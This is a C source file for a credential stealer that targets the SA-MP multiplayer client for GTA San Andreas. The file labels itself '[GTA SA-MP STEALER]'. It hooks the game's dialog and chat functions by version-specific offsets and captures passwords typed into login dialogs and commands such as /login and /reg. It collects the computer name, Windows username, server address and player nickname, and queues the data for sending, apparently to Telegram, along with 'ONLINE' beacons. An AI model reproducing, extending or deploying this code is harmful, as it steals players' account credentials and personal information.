#include <windows.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>

#include "hooks.h"
#include "telegram.h"
#include "util.h"

typedef struct SampVersion {
    const char *name;
    DWORD close_rva;
    DWORD chat_rva;
    DWORD get_player_pool_rva;
    DWORD get_local_name_rva;
    DWORD ref_netgame_rva;
    DWORD host_addr_off;
    DWORD hostname_off;
    DWORD port_off;
} SampVersion;

static const SampVersion g_versions[] = {
    /* name          close    chat     GetPool  GetName  RefNet    ipOff hostOff portOff */
    { "0.3.7-R1",    0x6C040, 0x57F0, 0x1160, 0x13CD0, 0x21A0F8, 0x20, 0x121, 0x225 },
    { "0.3.7-R2",    0x6C0F0, 0x57E0, 0x1170, 0x9FF0, 0x21A100, 0x1C, 0x11D, 0x221 },
    { "0.3.7-R3",    0x6FF40, 0x5820, 0x1160, 0xA170,  0x26E8DC, 0x30, 0x131, 0x235 },
    { "0.3.7-R4",    0x70660, 0x5A00, 0x1170, 0xA4D0,  0x26EA0C, 0x30, 0x131, 0x235 },
    { "0.3.7-R5",    0x70630, 0x5A10, 0x1170, 0xA4E0,  0x26EB94, 0x30, 0x131, 0x235 },
    { "0.3.DL-R1",   0x700D0, 0x5860, 0x1170, 0xA1D0,  0x2ACA24, 0x30, 0x131, 0x235 }
};

DWORD close_hook_back = 0;
DWORD chat_hook_back = 0;

static DWORD g_samp_base = 0;
static const SampVersion *g_ver = NULL;
static DWORD g_last_dialog_hash = 0;
static DWORD g_last_dialog_tick = 0;
static DWORD g_last_chat_hash = 0;
static DWORD g_last_chat_tick = 0;

static int close_prologue_matches(DWORD addr) {
    static const BYTE prologue[9] = { 0x55, 0x8B, 0xEC, 0x83, 0xE4, 0xF8, 0x6A, 0xFF, 0x68 };
    static const BYTE fs_mov[6] = { 0x64, 0xA1, 0x00, 0x00, 0x00, 0x00 };

    if (!is_readable((void *)addr, 0x13)) return 0;
    if (memcmp((void *)addr, prologue, sizeof(prologue)) != 0) return 0;
    if (memcmp((void *)(addr + 0x0D), fs_mov, sizeof(fs_mov)) != 0) return 0;
    return 1;
}

static const SampVersion *detect_version(DWORD base) {
    size_t i;
    for (i = 0; i < sizeof(g_versions) / sizeof(g_versions[0]); i++) {
        if (close_prologue_matches(base + g_versions[i].close_rva))
            return &g_versions[i];
    }
    return NULL;
}

static DWORD fnv1a(const char *s, DWORD seed) {
    DWORD h = seed ? seed : 2166136261u;
    while (s && *s) {
        h ^= (unsigned char)*s++;
        h *= 16777619u;
    }
    return h;
}

static size_t appendf(char *buf, size_t cap, size_t pos, const char *fmt, ...) {
    va_list ap;
    int n;

    if (!buf || cap == 0) return 0;
    if (pos >= cap - 1) return cap - 1;
    va_start(ap, fmt);
    n = _vsnprintf(buf + pos, cap - pos, fmt, ap);
    va_end(ap);
    if (n < 0) {
        buf[cap - 1] = 0;
        return cap - 1;
    }
    pos += (size_t)n;
    if (pos >= cap) pos = cap - 1;
    buf[pos] = 0;
    return pos;
}

static void flatten_text(char *s) {
    if (!s) return;
    for (; *s; s++) {
        if (*s == '\r' || *s == '\n' || *s == '\t') *s = ' ';
    }
}

typedef void *(__attribute__((thiscall)) *get_pool_fn)(void *);
typedef const char *(__attribute__((thiscall)) *get_name_fn)(void *);

static void collect_server_info(char *ip, size_t ip_cap,
                                char *hostname, size_t hostname_cap,
                                int *port, char *nick, size_t nick_cap) {
    DWORD *p_net;
    void *ng;
    void *pool;
    const char *name;

    if (ip && ip_cap) ip[0] = 0;
    if (hostname && hostname_cap) hostname[0] = 0;
    if (nick && nick_cap) nick[0] = 0;
    if (port) *port = 0;

    if (!g_samp_base || !g_ver) return;

    p_net = (DWORD *)(g_samp_base + g_ver->ref_netgame_rva);
    if (!is_readable(p_net, sizeof(DWORD))) return;
    ng = (void *)(*p_net);
    if (!ng || !is_readable(ng, 0x250)) return;

    if (ip && ip_cap)
        safe_copy_str(ip, ip_cap, (const char *)ng + g_ver->host_addr_off);
    if (hostname && hostname_cap)
        safe_copy_str(hostname, hostname_cap, (const char *)ng + g_ver->hostname_off);
    if (port && is_readable((const char *)ng + g_ver->port_off, sizeof(int)))
        *port = *(int *)((const char *)ng + g_ver->port_off);

    if (nick && nick_cap) {
        get_pool_fn gp = (get_pool_fn)(g_samp_base + g_ver->get_player_pool_rva);
        get_name_fn gn = (get_name_fn)(g_samp_base + g_ver->get_local_name_rva);
        pool = gp(ng);
        if (pool && is_readable(pool, 8)) {
            name = gn(pool);
            if (name) safe_copy_str(nick, nick_cap, name);
        }
    }
}

static size_t append_context(char *buf, size_t cap, const char *kind, int include_server) {
    char comp[64] = {0};
    char user[128] = {0};
    char exe[MAX_PATH] = {0};
    char ip[260] = {0};
    char hostname[260] = {0};
    char nick[64] = {0};
    char ts[40] = {0};
    DWORD sz;
    int port = 0;
    size_t pos = 0;

    sz = (DWORD)sizeof(comp);
    if (!GetComputerNameA(comp, &sz)) comp[0] = 0;
    GetEnvironmentVariableA("USERNAME", user, (DWORD)sizeof(user));
    GetModuleFileNameA(NULL, exe, (DWORD)sizeof(exe));
    exe[sizeof(exe) - 1] = 0;
    now_local_string(ts, sizeof(ts));
    if (include_server && g_samp_base && g_ver) {
        collect_server_info(ip, sizeof(ip), hostname, sizeof(hostname), &port,
                            nick, sizeof(nick));
    }

    pos = appendf(buf, cap, pos, "[GTA SA-MP STEALER] %s\n", kind ? kind : "EVENT");
    pos = appendf(buf, cap, pos, "PC: %s\\%s\n", comp[0] ? comp : "?", user[0] ? user : "?");
    pos = appendf(buf, cap, pos, "Game: %s\n", exe[0] ? exe : "?");
    pos = appendf(buf, cap, pos, "SA-MP: %s\n", g_ver ? g_ver->name : "unknown");
    pos = appendf(buf, cap, pos, "Time: %s\n", ts);
    if (ip[0] || hostname[0] || port) {
        pos = appendf(buf, cap, pos, "Server: %s:%d", ip[0] ? ip : "?", port);
        if (hostname[0]) pos = appendf(buf, cap, pos, " | %s", hostname);
        pos = appendf(buf, cap, pos, "\n");
    }
    if (nick[0]) pos = appendf(buf, cap, pos, "Nick: %s\n", nick);
    return pos;
}

void on_dialog_close(void *dlg, int button) {
    int active, type;
    void *editbox;
    wchar_t *wtext_ptr;
    wchar_t wbuf[512];
    char input_utf8[1536];
    char caption_raw[96];
    char caption_utf8[256];
    char text_raw[512];
    char text_utf8[1536];
    char msg[4096];
    size_t pos;
    DWORD hash, now;
    unsigned int dialog_id;
    int serverside;
    char *text_ptr;

    if (!dlg || !is_readable(dlg, 0x84)) return;

    active = *(int *)((const char *)dlg + 0x28);
    type = *(int *)((const char *)dlg + 0x2C);
    if (!active) return;
    if (type != 1 && type != 3) return; /* DIALOG_STYLE_INPUT / PASSWORD */

    editbox = *(void **)((const char *)dlg + 0x24);
    if (!editbox || !is_readable(editbox, 0x51)) return;
    wtext_ptr = *(wchar_t **)((const char *)editbox + 0x4D);
    if (!wtext_ptr) return;
    if (safe_copy_wstr(wbuf, sizeof(wbuf) / sizeof(wbuf[0]), wtext_ptr) == 0)
        return;

    if (wide_to_utf8(wbuf, input_utf8, sizeof(input_utf8)) <= 0) return;
    truncate_utf8(input_utf8, 900);

    dialog_id = *(unsigned int *)((const char *)dlg + 0x30);
    serverside = *(int *)((const char *)dlg + 0x81);

    caption_raw[0] = 0;
    safe_copy_str(caption_raw, sizeof(caption_raw),
                  (const char *)dlg + 0x40);
    caption_utf8[0] = 0;
    if (caption_raw[0]) cp1251_to_utf8(caption_raw, caption_utf8, sizeof(caption_utf8));

    text_raw[0] = 0;
    text_ptr = *(char **)((const char *)dlg + 0x34);
    if (text_ptr) safe_copy_str(text_raw, sizeof(text_raw), text_ptr);
    text_utf8[0] = 0;
    if (text_raw[0]) {
        cp1251_to_utf8(text_raw, text_utf8, sizeof(text_utf8));
        flatten_text(text_utf8);
        truncate_utf8(text_utf8, 300);
    }

    now = GetTickCount();
    hash = fnv1a(input_utf8, (DWORD)(dialog_id * 2654435761u + (DWORD)type));
    if (hash == g_last_dialog_hash && (DWORD)(now - g_last_dialog_tick) < 8000)
        return;
    g_last_dialog_hash = hash;
    g_last_dialog_tick = now;

    pos = append_context(msg, sizeof(msg), "DIALOG", 1);
    pos = appendf(msg, sizeof(msg), pos,
                  "Dialog: id=%u type=%s button=%d serverside=%d\n",
                  dialog_id, (type == 3) ? "PASSWORD" : "INPUT", button, serverside);
    if (caption_utf8[0])
        pos = appendf(msg, sizeof(msg), pos, "Title: %s\n", caption_utf8);
    if (text_utf8[0])
        pos = appendf(msg, sizeof(msg), pos, "Prompt: %s\n", text_utf8);
    pos = appendf(msg, sizeof(msg), pos, "Input: %s\n", input_utf8);

    debug_log("DIALOG captured type=%d id=%u input=%s", type, dialog_id, input_utf8);
    tg_queue_push(msg);
}

static int is_login_command(const char *cmd) {
    static const char *names[] = {
        "login", "log", "auth", "authorize", "autorize", "pass", "password",
        "signin", "signup", "reg", "register", "enter", "check", NULL
    };
    int i;
    for (i = 0; names[i]; i++) {
        if (equals_ci(cmd, names[i])) return 1;
    }
    return 0;
}

void on_chat_send(const char *text) {
    char raw[512];
    char cmd[32];
    char *p, *arg;
    size_t n, pos;
    char msg[2048];
    DWORD hash, now;

    if (!text) return;
    if (safe_copy_str(raw, sizeof(raw), text) < 2) return;
    trim_inplace(raw);
    if (raw[0] != '/') return;

    p = raw + 1;
    n = 0;
    while (*p && *p != ' ' && *p != '\t' && n + 1 < sizeof(cmd)) {
        cmd[n++] = *p++;
    }
    cmd[n] = 0;
    if (n == 0) return;
    if (!is_login_command(cmd)) return;

    while (*p == ' ' || *p == '\t') p++;
    if (!*p) return;
    arg = p;
    trim_inplace(arg);
    if (!arg[0]) return;

    now = GetTickCount();
    hash = fnv1a(arg, fnv1a(cmd, 0));
    if (hash == g_last_chat_hash && (DWORD)(now - g_last_chat_tick) < 8000)
        return;
    g_last_chat_hash = hash;
    g_last_chat_tick = now;

    pos = append_context(msg, sizeof(msg), "CHAT", 1);
    pos = appendf(msg, sizeof(msg), pos, "Command: /%s\n", cmd);
    pos = appendf(msg, sizeof(msg), pos, "Input: %s\n", arg);
    pos = appendf(msg, sizeof(msg), pos, "Raw: %s\n", raw);

    debug_log("CHAT captured cmd=/%s arg=%s", cmd, arg);
    tg_queue_push(msg);
}

void samp_send_dll_beacon(void) {
    char msg[1024];
    size_t pos = append_context(msg, sizeof(msg), "ONLINE", 0);
    pos = appendf(msg, sizeof(msg), pos, "Hooks: waiting for samp.dll\n");
    tg_queue_push(msg);
}

void samp_install(HMODULE samp) {
    DWORD base;
    const SampVersion *v;
    int close_ok = 0, chat_ok = 0;

    if (!samp) return;
    base = (DWORD)samp;
    v = detect_version(base);
    if (!v) {
        debug_log("samp.dll loaded at %p but version not recognized", samp);
        return;
    }
    g_samp_base = base;
    g_ver = v;
    debug_log("detected SA-MP %s at %p", v->name, samp);

    close_ok = install_hook6(base + v->close_rva + 0x0D,
                             (DWORD)close_hook_stub, &close_hook_back);
    debug_log("dialog close hook @ %p -> %s (back=%p)",
              (void *)(base + v->close_rva + 0x0D),
              close_ok ? "ok" : "failed", (void *)close_hook_back);

    chat_ok = install_hook6(base + v->chat_rva,
                            (DWORD)chat_hook_stub, &chat_hook_back);
    debug_log("chat hook @ %p -> %s (back=%p)",
              (void *)(base + v->chat_rva),
              chat_ok ? "ok" : "failed", (void *)chat_hook_back);
    {
        char msg[1024];
        size_t pos = append_context(msg, sizeof(msg), "ONLINE", 0);
        pos = appendf(msg, sizeof(msg), pos,
                      "Hooks: dialog=%s chat=%s\n",
                      close_ok ? "ok" : "FAIL", chat_ok ? "ok" : "FAIL");
        tg_queue_push(msg);
    }
}
